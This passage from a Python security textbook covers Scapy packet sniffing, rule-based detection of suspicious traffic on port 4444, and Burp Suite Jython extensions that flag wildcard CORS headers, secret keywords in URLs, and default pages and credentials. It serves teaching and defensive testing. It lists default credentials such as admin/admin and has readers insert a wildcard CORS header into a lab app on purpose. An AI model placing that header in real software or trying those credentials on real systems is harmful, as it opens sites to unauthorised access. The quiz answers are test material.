We imported Scapy library. Scapy is a powerful Python library for packet manipulation and network analysis. It allows you to work with IP and TCP layers for packet analysis. def process_packet(packet): It defines a function called process_packet that takes a packet as input. This function processes each captured packet and extracts information from it.

*   From line 5 to line 9: The code checks if the packet has both IP and TCP layers using the haslayer method. If the packet has both layers, it proceeds to extract information such as source IP, destination IP, source port, and destination port from the packet.
*   From line 11 to line 23: The code checks the source and destination ports against specific values. If the ports match certain conditions, the ports are colored. Ports 80 and 443 are colored in red, while port 4444 is colored in blue, and then print them.
*   From line 25 to 28: The main function is defined. It uses the sniff function from Scapy to capture packets on the network interface eth0 with a filter for the IP address 192.168.180.128\. The prn parameter is set to process_packet, which means that for each captured packet, the process_packet function will be called to process and display information about the packet.

![](images/Figure_11.9.png)

Figure 11.9: Capture network packets Script

As we see in [Figure 11.9](#ch11.xhtml_fig11-9), we captured our suspicious IP have a connection over port 80 and 443 which ping highlighted in red and port 4444 and highlighted in blue.

Detecting malicious activities as part of network forensics requires a comprehensive approach and the use of various techniques. We are going to create a Python script that demonstrates a simple rule-based approach to detect potential malicious activities based on specific network patterns:

1.  import re
2.  from termcolor import colored

4.  def  detect_malicious_activities(packet):
5.  # Extract relevant information from the packet
6.  src_ip = packet['src_ip']
7.  dst_ip = packet['dst_ip']
8.  src_port = packet['src_port']
9.  dst_port = packet['dst_port']
10.  payload = packet['payload']

12.  # Check for known patterns of malicious activities
13.  if re.search(r'malware', payload, re.IGNORECASE):
14.  print(f"Potential malware detected! Source IP: {src_ip}, Destination IP: {dst_ip}")

16.  if dst_port == 22  and src_port != 22:
17.  print(f"Possible SSH brute-force attack detected! Source IP: {src_ip}, Destination IP: {dst_ip}")

19.  if dst_port == 80  and len(payload) > 1000:
20.  print(f"Potential HTTP flood attack detected! Source IP: {src_ip}, Destination IP: {dst_ip}")

22.  if dst_ip == '192.168.180.128'  and dst_port == 4444:
23.  print(colored(f"Connection to IP 192.168.180.128 on port 4444 detected!", 'red'))
24.  print(f"Source IP: {src_ip}, Destination IP: {dst_ip}, Destination Port: {dst_port}")

26.  # Add more rules and patterns for detecting other malicious activities

28.  def  main():
29.  # Simulate a packet capture
30.  packets = [
31.  {'src_ip': '192.168.1.10', 'dst_ip': '192.168.1.20', 'src_port': 1234, 'dst_port': 80, 'payload': 'GET / HTTP/1.1 ...'},
32.  {'src_ip': '192.168.2.15', 'dst_ip': '192.168.2.10', 'src_port': 22, 'dst_port': 22, 'payload': 'SSH login attempt ...'},
33.  {'src_ip': '192.168.3.5', 'dst_ip': '192.168.180.128', 'src_port': 4321, 'dst_port': 4444, 'payload': 'Connection payload ...'},
34.  {'src_ip': '192.168.4.12', 'dst_ip': '192.168.4.20', 'src_port': 5678, 'dst_port': 80, 'payload': 'Normal HTTP request ...'},
35.  ]

37.  # Process each captured packet
38.  for packet in packets:
39.  detect_malicious_activities(packet)

41.  if __name__ == '__main__':
42.  main()

We have imported re: This line imports the re module, which provides support for regular expressions in Python. Regular expressions are used to search for specific patterns in text. Let us take a look at them:

*   def detect_malicious_activities(packet): This function is responsible for detecting potential malicious activities based on the information extracted from the packet.
*   From line 6 to 10: The code extracts relevant information from the packet dictionary. It retrieves the source IP, destination IP, source port, destination port, and payload from the packet dictionary.
*   From line 12 to 25: The code checks for known patterns of malicious activities using various conditions. For example, it searches for the word ‘malware’ (case-insensitive) in the payload and prints a message if found. It also checks if the destination port is 22 (SSH) and the source port is not 22, indicating a possible SSH brute-force attack. If the destination port is 80 (HTTP) and the payload length is greater than 1000, it suggests a potential HTTP flood attack. If the destination IP is ‘192.168.180.128’ and the destination port is 4444, it prints a colored message indicating a connection to that IP on port 4444\. We can add more patterns if we want.
*   From line 29 to 35: The code simulates a packet capture by creating a list of dictionaries, where each dictionary represents a packet with specific source IP, destination IP, source port, destination port, and payload. These packets are used to simulate the captured packets for analysis.

In summary, this code defines a function to detect potential malicious activities based on patterns and conditions and then processes a list of simulated packets to analyze them for possible malicious behavior. The script prints messages for each detected activity or connection, and colors the output using the termcolor library for enhanced visibility. Please refer to the following figure:

![](images/Figure_11.10.png)

Figure 11.10: Capture network packets script

As we see in [Figure 11.10](#ch11.xhtml_fig11-10), there is a malicious connection being detected on 4444.

[Conclusion](#contents.xhtml_sc2_298a)

In the first part of this chapter, we learned about file analysis by understanding the types of file analysis and how to preform executables files analysis by creating script that extract metadata. We also learned the PDF file structures and how to extract metadata, content, and other information from PDF files to detect any possible suspicious PDF files. We have learned how to create scripts that can analyze TXT files by creating scripts that can compare between two txt files and show the similarities and differences between them, and creating a script that can search for any specific content from our choice inside txt files. We also learned how to visualize and display our script output in charts.

In the second part of the chapter, we learned how to use Scpay in network forensics and how to create script that can meet out requirements such as creating script that can capture packets from specific IP address on specific port. We also learned about how to use Python to create rules that can identify any possible malicious activities.

[General questions](#contents.xhtml_sc2_299a)

1.  File code analysis: This type of analysis relies on comparing the file’s attributes, such as hashes or code patterns, with a database of known malware signatures or indicators of compromise. True/false
2.  PDF cross-reference table component: It contains a pointer to the cross-reference table and other special objects, as well as information about the file, such as the number of objects. True/false
3.  Actions is one of the malicious contents in PDF files. True/false
4.  AcroForm: This stands for Additional Actions. It is used to specify actions that are to be taken in response to various trigger events, such as opening the page. True/false
5.  EmbeddedFile: This keyword is used to reference a file that has been embedded within the PDF. True/false
6.  Fiddler: A web debugging proxy that captures and analyzes HTTP(S) traffic between a computer and the internet. True/false

[Programming questions](#contents.xhtml_sc2_300a)

1.  hashlib module provides a collection of secure hash and message digest algorithms. True/false
2.  PyPDF2 is a Python package that wraps the libmagic file type identification library. True/false
3.  Seaborn can be utilized to create charts, graphs, and visual representations of forensic data. True/false
4.  The re module, which provides support for regular expressions in Python. True/false

[Answers](#contents.xhtml_sc3_ans11a)

General Questions:

1.  False
2.  False
3.  True
4.  False
5.  True
6.  True

Programming Questions:

1.  True
2.  False
3.  True
4.  True

[Programming challenge](#contents.xhtml_sc2_301a)

Mark is a member of the incident response team they were investigating a cyber breach of the company Mark wants to create a script that can help to detect suspicious connections on port 5555 on a specific IP address; he also wants to see if any IP address is sending any data to C2 server works in HTTP protocol.

[Further readings](#contents.xhtml_sc2_302a)

*   [https://opensource.adobe.com/dc-acrobat-sdk-docs/pdfstandards/pdfreference1.0.pdf](https://opensource.adobe.com/dc-acrobat-sdk-docs/pdfstandards/pdfreference1.0.pdf)
*   [https://matplotlib.org/](https://matplotlib.org/)
*   [https://scapy.readthedocs.io/en/latest/](https://scapy.readthedocs.io/en/latest/)

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 12Python with Burp Suite](#contents.xhtml_ch12a)

[Introduction](#contents.xhtml_sc2_303a)

In today’s digital age, web applications serve as the backbone of many services that people rely on daily. From online banking to e-commerce, social networking platforms to cloud-based productivity tools, web applications are intricately woven into the fabric of modern life. As their significance continues to soar, so does the urgency to ensure their security, making web application penetration testing an essential practice. Cyber threats are not static. New vulnerabilities are discovered regularly, and exploit techniques become more sophisticated. Every feature added to a web application introduces potential vulnerabilities. As businesses race to offer richer user experiences, they inadvertently expand the attack surface for malicious actors. Regular penetration testing ensures that applications remain resilient against the latest threats.

Burp Suite is a leading software tool used for web security testing. Developed by PortSwigger, it is a comprehensive suite of tools designed to aid penetration testers in the task of identifying and exploiting vulnerabilities within web applications. The suite’s capabilities range from intercepting and analyzing web traffic to automating vulnerability scans and brute force attacks. Burp Suite has a feature that allows penetration testers to write their extensions, add them to Burp Suite, and use them. In this chapter, we will learn how to write a Burp Suite extender using Python.

[Structure](#contents.xhtml_sc2_304a)

In this chapter, we will discuss the following topics:

*   Burp Suite features
*   Burp Suite extensions
*   Jython
*   Detecting misconfiguration
*   Cross-origin resource sharing
*   Sensitive data exposure
*   Default credentials or pages
*   Detecting vulnerabilities
*   Detecting cross-site scripting
*   Burp Suite Professional
*   OWASP Zed Attack Proxy

[Objectives](#contents.xhtml_sc2_305a)

By the end of this chapter, we will be able to understand the Burp Suite features and extensions. We will also learn how to install Jython, which will allow us to use different Burp Suite extensions. We will start with web application misconfiguration and how to write scripts that can detect cross-domain resource sharing, sensitive data exposure, and default credentials or pages. Also, we will learn how to use Python 3 to detect open redirect and cross-site scripting.

[Burp Suite features](#contents.xhtml_sc2_306a)

Burp Suite comes with many features which allow the penetration testers to conduct more effective web application security assessment. Let us take a look at them:

*   Proxy:
    *   Description: Acts as a man-in-the-middle between the user’s browser and the target web application. It allows users to intercept, view, and modify the HTTP/HTTPS traffic passing through it.
    *   Use case: Helpful in understanding how web applications process requests and responses and in real-time manipulation of traffic for testing.
*   Scanner:
    *   Description: An automated vulnerability detection tool that scans web applications for common vulnerabilities like SQL injection, XSS, and CSRF, among others.
    *   Use case: Accelerates the vulnerability assessment phase and helps to identify potential weak points in an application.
*   Intruder:
    *   Description: Facilitates automation of custom attacks on web applications. It offers four attack types: Sniper, Battering Ram, Pitchfork, and Cluster Bomb.
    *   Use case: Useful for tasks like password brute-forcing, fuzzing, and automating customized attacks based on predefined payloads.
*   Repeater:
    *   Description: Allows users to manually modify and resend individual HTTP requests and analyze the responses.
    *   Use case: Perfect for closely inspecting specific request-response pairs and fine-tuning payloads.
*   Sequencer:
    *   Description: Analyzes the quality of randomness in a sample of session tokens or other important data items that are meant to be unpredictable.
    *   Use case: Assessing the strength of session tokens or other unpredictable values to ensure they cannot be easily guessed or predicted.
*   Comparer:
    *   Description: A tool for performing a side-by-side comparison of two sets of data.
    *   Use case: Helps in identifying subtle differences between two pieces of data, such as two different responses from a server.
*   Decoder:
    *   Description: Allows users to convert data into various encoding schemes.
    *   Use case: Decoding/encoding data into formats like URL encoding, HTML encoding, Base64, and more.
*   Extender:
    *   Description: Provides interfaces to integrate and use Burp extensions. Users can write their own plugins or use third-party plugins to extend Burp’s functionality.
    *   Use case: Introducing new features or customizing the tool to suit specific requirements.
*   Collaborator:
    *   Description: An external server component for Burp Suite used to identify vulnerabilities that are typically hard to find using conventional methods, such as out-of-band interactions.
    *   Use case: Discovering vulnerabilities like blind XSS, SSRF, and out-of-band SQL injection.
*   Project files and reporting:
    *   Description: Allows users to save the current state of their work into a project file. It also enables the generation of detailed reports based on the findings.
    *   Use case: Facilitates continuity in testing, collaboration among team members, and generation of structured reports for stakeholders.
*   Target:
    *   Description: Lists all the domains and pages that have been visited and allows users to define the scope of their testing.
    *   Use case: Keeping track of tested applications and ensuring tests are within predefined boundaries.
*   Spider:
    *   Description: A tool for automatically crawling web applications to discover content and functionality.
    *   Use case: Ensuring all parts of an application are discovered and assessed for vulnerabilities.

Each of these features has its own set of configurations and nuances that make Burp Suite a versatile and powerful tool for web application security testing. Whether used individually or in conjunction, they provide a comprehensive platform to assess, identify, and exploit vulnerabilities in the web application landscape.

[Burp Suite extensions](#contents.xhtml_sc2_307a)

Burp Suite’s functionality is not limited to its built-in features. The tool has an extensibility model that allows third-party developers to create plugins (or extensions) to enhance or add new features to Burp Suite. These extensions can range from new scanning capabilities and integrations with other tools to utility functionalities that improve the testing workflow.

The BApp Store is PortSwigger’s official repository of extensions for Burp Suite. It offers a variety of plugins created by the community as well as by PortSwigger themselves. Users can download and integrate these extensions into their instance of Burp Suite, adding extra capabilities and features to the tool.

*   Categorization: Extensions in the BApp Store are categorized based on their functionalities, such as:
    *   Scanner checks: Extensions that add additional vulnerability checks or improve existing ones.
    *   Payload processing: Tools that help in generating, encoding, or decoding payloads.
    *   Workflow utilities: Extensions that streamline the testing process.
    *   Extension helpers: Tools that assist in creating or working with other extensions, and many more.
*   Integration with Burp Suite: Many versions of Burp Suite include direct integration with the BApp Store. This means that users can browse, install, update, and manage extensions directly from within the Burp Suite interface without having to visit an external website.
*   Community-driven: One of the biggest strengths of the BApp Store is its community-driven nature. The community actively contributes by developing new extensions, which leads to a continuously evolving and expanding set of tools for Burp Suite users.

[Jython](#contents.xhtml_sc2_308a)

One of the primary reasons for using Jython is the ease with which it can interoperate with Java. With Jython, you can easily import and use Java classes as if they were Python modules. This means you can create instances of Java classes, call methods on Java objects, and even implement Java interfaces in Python. Since Jython runs on the JVM, any application or script written with it is inherently cross-platform, just like Java applications. Jython provides a way to run Python 2.x code on the JVM. This can be useful for organizations that invest significantly in Java and wish to leverage Python’s simplicity and expressiveness. Currently Jython 2.7.x only supports Python 2 and 3.x version under development, so we are going to move to Python 2\. In summary, Jython provides a bridge between the Java and Python worlds, bringing together the best of both.

Jython, when used in the context of Burp Suite, offers a range of benefits, particularly related to extending Burp Suite’s functionalities. Here is a breakdown of the benefits of integrating Jython with Burp Suite:

*   Burp Suite is developed in Java, and Jython allows for seamless integration between Python scripts and Java code. This means you can use Python to write extensions for Burp Suite, accessing the full range of Burp’s Java-based APIs. A penetration tester familiar with Python but not Java can still create custom plugins for Burp Suite without having to dive deep into Java’s syntax and nuances. Jython allows you to use both Java and Python libraries. This enables the use of Python’s vast ecosystem of libraries in a Burp Suite context.
*   Example: Imagine using Python’s requests library for advanced HTTP requests or leveraging other Python-based tools and integrating their results directly into Burp’s workflow. Also, if a tester encounters a unique vulnerability or scenario while testing, they can quickly write a Python script using Jython to automate or further probe the issue.

In essence, the combination of Jython with Burp Suite amalgamates the power of Java-based Burp Suite with the flexibility and simplicity of Python, offering penetration testers a versatile platform to cater to their diverse and evolving testing needs. We can download Jython from here [https://www.jython.org/download.html](https://www.jython.org/download.html).

[Jython installation](#contents.xhtml_sc3_309a)

Installing Jython can occur in two ways. Either we can download the installer and setup, or we can upload the standalone file, which is named something like jython-standalone-x.x.x.jar. to Burp Suite through the following steps:

1.  Open Burp Suite.
2.  Navigate to the Extender tab.
3.  Go to the Options sub-tab.
4.  Under Python Environment, locate the Location of the Jython standalone JAR file option.
5.  Click on the Select file... button and choose the path to your jython-standalone-x.x.x.jar file.
6.  Load the extension.

Now we can write our own custom extension and load them into Burp Suite. We may need to install Damn Vulnerable Web Application (DVWA) from here [https://github.com/digininja/DVWA](https://github.com/digininja/DVWA). You will find all instructions to install DVWA for both Linux and Windows.

[Detecting misconfiguration](#contents.xhtml_sc2_310a)

Misconfiguration refers to incorrect or suboptimal settings in web applications or the infrastructure they run on. This can range from leaving default settings and credentials unchanged, exposing sensitive information in error messages, improper file and directory permissions, to not setting up the right security headers. Many data breaches occur not due to sophisticated hacking techniques but simple misconfigurations. An improperly secured database, for instance, can expose sensitive user data to the public or malicious actors. Also, it can lead to unauthorized access to administrative interfaces or other sensitive parts of the web application. This can give attackers the ability to manipulate the application or even gain control over the entire server.

[Cross-origin resource sharing](#contents.xhtml_sc2_311a)

During their daily work, penetration testers and red teamers are required to complete a certain scope of IPs or web applications in a limited time, so they need extensions and plugins that can help them automate many manual processes. Since the Burp suite is the most used software for web applications, we are going to write an extension to detect misconfigured CORS.

Cross-origin resource sharing (CORS) is a security feature implemented by web browsers that controls how web pages in one origin can request and interact with resources hosted on another origin. An origin is defined by the combination of a protocol (HTTP or HTTPS), domain (or IP address), and port.

A CORS vulnerability arises when a web application misconfigures this feature, allowing unexpected or malicious origins to perform actions or access data that they should not be able to.

By default, the same-origin policy (SOP) prevents web pages from making requests to a different origin than the one that served the web page. This is a crucial security mechanism that prevents many types of attacks, like cross-site request forgery.

CORS is a way for servers to relax the same-origin policy by telling browsers that it is okay for pages from a different origin to request its resources. This is controlled by the access-control-allow-origin header sent by the server.

A common misconfiguration is when the server is set up to send an access-control-allow-origin header with a wildcard value (*), which means that any website can request its resources. While this may be okay for public APIs or resources, it is problematic for resources that are meant to be private or sensitive.

Another misconfiguration is when the server dynamically reflects the value of the origin header in the browser’s request in the access-control-allow-origin header of its response. This can allow an attacker to craft a malicious website that can access the resource by fooling the server into thinking it is a trusted origin.

Yet another issue is when the server does not properly validate the credentials for cross-origin requests, allowing potential data breaches. Before building our script, we need to configure DVWA to enable CROS. Locate the main configuration file. DVWA is built on PHP, so you will need to edit the main PHP files where the headers are set. Go to cd /var/www/html/dvwa One of the primary files executed for most DVWA interactions is index.php. Open index.php in a text editor (you might need administrative privileges): sudo nano index.php. Add the CORS header at the top after the opening <?php tag:

<?php

header('Access-Control-Allow-Origin: *');

// … rest of the file

Save and exit the editor. If you are using Apache on Kali, you can restart the service with: sudo systemctl restart apache2

1.  from burp import IBurpExtender
2.  from burp import IScannerCheck
3.  from burp import IScanIssue

5.  class  BurpExtender(IBurpExtender, IScannerCheck):

7.  def  registerExtenderCallbacks(self, callbacks):
8.  self._callbacks = callbacks
9.  self._helpers = callbacks.getHelpers()

11.  callbacks.setExtensionName("Custom CORS Scanner")
12.  callbacks.registerScannerCheck(self)
13.  return

15.  def  doPassiveScan(self, baseRequestResponse):
16.  issues = []

18.  # Parse the response headers
19.  response_info = self._helpers.analyzeResponse(baseRequestResponse.getResponse())
20.  headers = response_info.getHeaders()

22.  for header in  headers:
23.  if  "Access-Control-Allow-Origin: *"  in  header:
24.  issues.append(CustomScanIssue(
25.  baseRequestResponse.getHttpService(),
26.  self._helpers.analyzeRequest(baseRequestResponse).getUrl(),
27.  [self._callbacks.applyMarkers(baseRequestResponse, None, None)],
28.  "Misconfigured CORS header detected",
29.  "The server has set 'Access-Control-Allow-Origin' to '*', allowing any origin to access the resource.",
30.  "High", "Firm"
31.  ))
32.  break

34.  return issues

36.  class  CustomScanIssue(IScanIssue):
37.  def  __init__(self, httpService, url, httpMessages, name, detail, severity, confidence):
38.  self._httpService = httpService
39.  self._url = url
40.  self._httpMessages = httpMessages
41.  self._name = name
42.  self._detail = detail
43.  self._severity = severity
44.  self._confidence = confidence

46.  def  getUrl(self):
47.  return  self._url

49.  def  getIssueName(self):
50.  return  self._name

52.  def  getIssueType(self):
53.  return  0  # Not defined in any category

55.  def  getSeverity(self):
56.  return  self._severity

58.  def  getConfidence(self):
59.  return  self._confidence

61.  def  getIssueBackground(self):
62.  return None

64.  def  getRemediationBackground(self):
65.  return None

67.  def  getIssueDetail(self):
68.  return  self._detail

70.  def  getRemediationDetail(self):
71.  return None

73.  def  getHttpMessages(self):
74.  return  self._httpMessages

76.  def  getHttpService(self):
77.  return  self._httpService

Let us break the above code down. The first three lines we have used (IBurpExtender) as an interface that every Burp extension must implement. (IScannerCheck) is an interface for custom scan checks. (IScanIssue) is an interface representing an issue identified by Burp Scanner.

The main extension class in line 5 represents the main extension and implements two interfaces - the basic extension interface (IBurpExtender) and the scanner interface (IScannerCheck). In line 7 registerExtenderCallbacks is used to set up the extension within Burp. In lines 8 and 9, the callbacks object provides numerous helper methods and interfaces that are useful for the extension. In lines 11 and 12, we set the extension’s name and register it as a scanner check. In line 15 (doPassiveScan) is invoked for passive scanning. Passive scanning is non-intrusive and just inspects the traffic without modifying it. Then, in lines 18 and 19, we analyze the HTTP response to retrieve its headers. From line 22 to line 34 , we check if any header has a value of access-control-allow-origin: *, indicating a potential misconfiguration. If the above condition is true, it creates a new CustomScanIssue object (representing the detected issue) and appends it to the issues list. The second class in line 36 implements the IScanIssue interface. Each instance represents a potential security issue identified by the scanner. The __init__ method initializes the attributes like URL, severity, details, and so on. The other methods like getUrl(), getIssueName(), and so on, are getters that return specific attributes when called by Burp. getIssueType method returns 0, which indicates that the issue type is not categorized. You might want to define a specific category based on Burp’s categorizations.

![](images/Figure_12.1.jpg)

Figure 12.1: CORS detection in Burp Suite

As we have seen here, our extension was loaded and could detect the CORS. In summary, this extension passively scans web application traffic within Burp Suite. If it detects a response header access-control-allow-origin: *, which means any origin can access the resource, it flags this as a high-severity, firm-confidence issue. This is to notify the user that the web application might have a misconfigured CORS setting, which could potentially expose it to certain types of web vulnerabilities.

[Sensitive data exposure](#contents.xhtml_sc2_312a)

Another type of vulnerability the penetration testers and red teams look for is sensitive data exposure in URLs that can lead to many impacts, such as credentials theft or total compromise. Looking for sensitive data exposure in URLs requires some time to look at manually since every application has its own method of building and different languages. We are going to build a basic one that looks for common words or keys that may be exposed, as shown:

1.  from burp import IBurpExtender
2.  from burp import IScannerCheck
3.  from burp import IScanIssue

5.  SENSITIVE_KEYWORDS = ['password', 'token', 'api_key', 'secret', 'credential', 'xss_r']

7.  class  BurpExtender(IBurpExtender, IScannerCheck):

9.  def  registerExtenderCallbacks(self, callbacks):
10.  self._callbacks = callbacks
11.  self._helpers = callbacks.getHelpers()

13.  callbacks.setExtensionName("Sensitive Data in URL Scanner")
14.  callbacks.registerScannerCheck(self)
15.  return

17.  def  doPassiveScan(self, baseRequestResponse):
18.  issues = []

20.  # Extract URL from the request
21.  url = self._helpers.analyzeRequest(baseRequestResponse).getUrl().getPath()

23.  for keyword in  SENSITIVE_KEYWORDS:
24.  if keyword in  url:
25.  issues.append(CustomScanIssue(
26.  baseRequestResponse.getHttpService(),
27.  self._helpers.analyzeRequest(baseRequestResponse).getUrl(),
28.  [self._callbacks.applyMarkers(baseRequestResponse, None, None)],
29.  "Sensitive Data in URL detected",
30.  "The URL contains a potential sensitive keyword: {}. This may expose sensitive information to malicious users.".format(keyword),
31.  "Medium", "Certain"
32.  ))
33.  break

35.  return issues

37.  class  CustomScanIssue(IScanIssue):
38.  def  __init__(self, httpService, url, httpMessages, name, detail, severity, confidence):
39.  self._httpService = httpService
40.  self._url = url
41.  self._httpMessages = httpMessages
42.  self._name = name
43.  self._detail = detail
44.  self._severity = severity
45.  self._confidence = confidence

47.  def  getUrl(self):
48.  return  self._url

50.  def  getIssueName(self):
51.  return  self._name

53.  def  getIssueType(self):
54.  return  0  # Not defined in any category

56.  def  getSeverity(self):
57.  return  self._severity

59.  def  getConfidence(self):
60.  return  self._confidence

62.  def  getIssueBackground(self):
63.  return  "Sensitive data exposure through URLs is a common misconfiguration where application developers unintentionally expose sensitive data, such as credentials, in URLs. This information can be logged in various places and can lead to data breaches."

65.  def  getRemediationBackground(self):
66.  return  "Always avoid placing sensitive data in URLs. Instead, use POST requests or other mechanisms that hide the data from URLs."

68.  def  getIssueDetail(self):
69.  return  self._detail

71.  def  getRemediationDetail(self):
72.  return  "Review the application code and modify it to ensure sensitive data is not included in URLs."

74.  def  getHttpMessages(self):
75.  return  self._httpMessages

77.  def  getHttpService(self):
78.  return  self._httpService

The first three lines as we mentioned before, we have used (IBurpExtender) and (IScannerCheck) for custom scan checks. (IScanIssue) has been used for representing an issue identified by Burp Scanner. In line 5, it defines a list of keywords that are considered sensitive. The scanner will raise an alert if any of these are found in a URL. We add (xss_r) as keywords that exist in the DVWA (Reflected XSS) page to verify our extension. In line 7, it is the main class for the extension. It implements two interfaces: IBurpExtender and IScannerCheck. From line 9 to line 15, this method is the entry point for extensions. Callbacks provide numerous methods that can be used to interact with Burp Suite. Inside this method, the extension’s name is set, and it registers itself as a scanner check. From line 17 to 35 The function doPassiveScan defines the logic that will be executed during the passive scanning phase: Inside this method, the following tasks are performed:

First, it retrieves the URL from the request, then loops through the SENSITIVE_KEYWORDS list to check if any keyword exists in the URL. If a match is found, it creates an instance of the CustomScanIssue class (explained below) and adds it to the issues list. It returns the issues list to Burp Suite, which will then display any found issues to the user.

In line 37 till the end (class CustomScanIssue(IScanIssue)) defines the custom scan issue that will be raised if a keyword from SENSITIVE_KEYWORDS is detected in a URL. The class implements the IScanIssue interface. This class has several methods that return specific details about the detected issue:

*   getUrl(): Returns the URL where the issue was found.
*   getIssueName(): Returns the name of the detected issue.
*   getIssueType(): Returns an issue type identifier. It is set to 0, meaning it does not fall into a predefined category in Burp.
*   getSeverity(): Returns the severity of the issue.
*   getConfidence(): Returns the confidence level of the issue.
*   getIssueBackground(): Returns background information about the issue.
*   getRemediationBackground(): Provides information on how to remediate the issue.
*   getIssueDetail(): Returns detailed information about the specific instance of the issue.
*   getRemediationDetail(): Gives detailed information on how to address the detected issue.
*   getHttpMessages(): Returns HTTP messages associated with the issue.
*   getHttpService(): Returns the HTTP service where the issue was found.

The explanations provided in the getIssueBackground() and getRemediationBackground() methods give the user and the developer context about the detected issue and suggestions for remediation.

In summary, this extension performs a passive scan of web application requests and checks for the presence of sensitive keywords in the URLs. If such a keyword is detected, it raises an issue in Burp Suite, providing the user with all the necessary details about the potential vulnerability. Let us test our extension:

![](images/Figure_12.2.jpg)

Figure 12.2: Sensitive keywords detection Burp Suite

As we see in [Figure 12.2](#ch12.xhtml_fig12-2), our extension loaded and was able to detect (xss_r) as sensitive keyword was found.

[Default credentials or pages](#contents.xhtml_sc2_313a)

In the realm of cybersecurity, one of the common vulnerabilities faced by web applications is the oversight of leaving default credentials or pages active and accessible. Default credentials are the username and password combinations set by software manufacturers for initial logins post-installation. Examples include admin/admin, root/root, and user/password. While these are set for ease of initial setup, they are widely known and can be easily exploited if not changed. Many web applications and systems come with pre-configured landing pages, admin dashboards, or installation files. These are called default pages, and are often recognizable by standard URLs or paths like /admin, /login, or /install.php.

Default credentials, if not changed, provide a straightforward way for malicious entities to gain unauthorized access. Since these defaults are well-documented and widely recognized, they are often the first attempt in a brute-force login attack. Default pages can inadvertently disclose information about the software, its version, or its configuration, potentially making it easier for an attacker to exploit known vulnerabilities of that particular version or setup. With access to default admin pages or using default credentials, attackers might modify the application settings, insert malicious code, or even damage the system. Let us write an extension that can detect default passwords and pages:

1.  from burp import IBurpExtender
2.  from burp import IScannerCheck
3.  from burp import IScanIssue

5.  DEFAULT_PAGES = ['admin', 'login', 'install.php', 'setup.php']
6.  DEFAULT_CREDS = [('admin', 'admin'), ('root', 'root'), ('user', 'password')]

8.  class  BurpExtender(IBurpExtender, IScannerCheck):

10.  def  registerExtenderCallbacks(self, callbacks):
11.  self._callbacks = callbacks
12.  self._helpers = callbacks.getHelpers()

14.  callbacks.setExtensionName("Default Pages and Credentials Scanner")
15.  callbacks.registerScannerCheck(self)
16.  return

18.  def  doPassiveScan(self, baseRequestResponse):
19.  issues = []

21.  # Extract URL from the request
22.  url = self._helpers.analyzeRequest(baseRequestResponse).getUrl().getPath()

24.  for page in  DEFAULT_PAGES:
25.  if url.endswith(page):
26.  issues.append(CustomScanIssue(
27.  baseRequestResponse.getHttpService(),
28.  self._helpers.analyzeRequest(baseRequestResponse).getUrl(),
29.  [self._callbacks.applyMarkers(baseRequestResponse, None, None)],
30.  "Potential Default Page Detected",
31.  "The URL ends with a potential default page: %s. This may indicate an improperly configured application." % page,
32.  "Medium", "Firm"
33.  ))
34.  break

36.  body = self._helpers.bytesToString(baseRequestResponse.getRequest())
37.  for user, passw in  DEFAULT_CREDS:
38.  if user in body and passw in  body:
39.  issues.append(CustomScanIssue(
40.  baseRequestResponse.getHttpService(),
41.  self._helpers.analyzeRequest(baseRequestResponse).getUrl(),
42.  [self._callbacks.applyMarkers(baseRequestResponse, None, None)],
43.  "Potential Default Credentials Detected",
44.  "Possible default credentials %s/%s found in request." % (user, passw),
45.  "High", "Firm"
46.  ))
47.  break

49.  return issues

51.  class  CustomScanIssue(IScanIssue):
52.  def  __init__(self, httpService, url, httpMessages, name, detail, severity, confidence):
53.  self._httpService = httpService
54.  self._url = url
55.  self._httpMessages = httpMessages
56.  self._name = name
57.  self._detail = detail
58.  self._severity = severity
59.  self._confidence = confidence

61.  def  getUrl(self):
62.  return  self._url

64.  def  getIssueName(self):
65.  return  self._name

67.  def  getIssueType(self):
68.  return  0  # Not defined in any category

70.  def  getSeverity(self):
71.  return  self._severity

73.  def  getConfidence(self):
74.  return  self._confidence

76.  def  getIssueBackground(self):
77.  return  "Default pages and credentials pose a security risk as they can give attackers easy access to an application."

79.  def  getRemediationBackground(self):
80.  return  "Always change default credentials and remove default pages or installation files after setting up any application."

82.  def  getIssueDetail(self):
83.  return  self._detail

85.  def  getRemediationDetail(self):
86.  return  "Review the application configuration and ensure all default pages are removed and credentials are changed."

88.  def  getHttpMessages(self):
89.  return  self._httpMessages

91.  def  getHttpService(self):
92.  return  self._httpService

The above code provides a Burp Suite extension that scans for default web pages and credentials in web applications. Let us break down the code:

*   From line 1 to 6: We have imported the required modules and classes from the Burp Suite Extender API are imported. Then, we list the potential default page names/paths, and we provide tuples containing potential default username and password combinations.
*   From lines 9 to 48: The main class for the extension, which implements two interfaces, IBurpExtender (basic extension setup) and IscannerCheck (custom scanning checks).
*   registerExtenderCallbacks: This method is automatically called when the extension is loaded. It sets up the extension’s name and registers the scanning capability.
*   doPassiveScan: The main scanning method. It takes a request-response pair (baseRequestResponse) and checks for the presence of default pages and credentials. First, it extracts the path of the URL from the request and checks if any default pages are present. It converts the body of the request to a string and checks for the presence of default credentials. If any default pages or credentials are found, a CustomScanIssue (defined later) is created with the details and added to the issues list. Finally, it returns the issues list.
*   From line 51 till 74: The CustomScanIssue class implements IScanIssue from Burp’s API. This represents a custom scan issue that can be shown in Burp’s results. The __init__ method initializes the scan issue with details like the service, URL, message, issue name, details, severity, and confidence. Several getter methods (getUrl, getIssueName, and so on) provide information about the issue when requested by Burp Suite.
*   getIssueBackground: it provides general background about the type of issue detected.
*   getRemediationBackground: It suggests general remediation steps for this kind of issue.
*   getIssueDetail: Returns specific details about the particular instance of the issue foundgetRemediationDetail: Offers specific remediation guidance for the particular instance of the issue detected.

Let us test our script:

![](images/Figure_12.3.jpg)

Figure 12.3: Default pages and passwords detection Burp Suite

The extension is designed for passive scanning. Passive scanning involves analyzing applications based on the traffic they generate, without sending any additional requests. When Burp Suite encounters a request/response pair that matches the criteria specified in the doPassiveScan method, it will generate a custom scan issue in the scanner results. In essence, this extension provides an automated way to detect the presence of potential default pages and credentials in web applications, raising alerts for possible misconfigurations that could lead to security vulnerabilities.

[Detecting vulnerabilities](#contents.xhtml_sc2_314a)

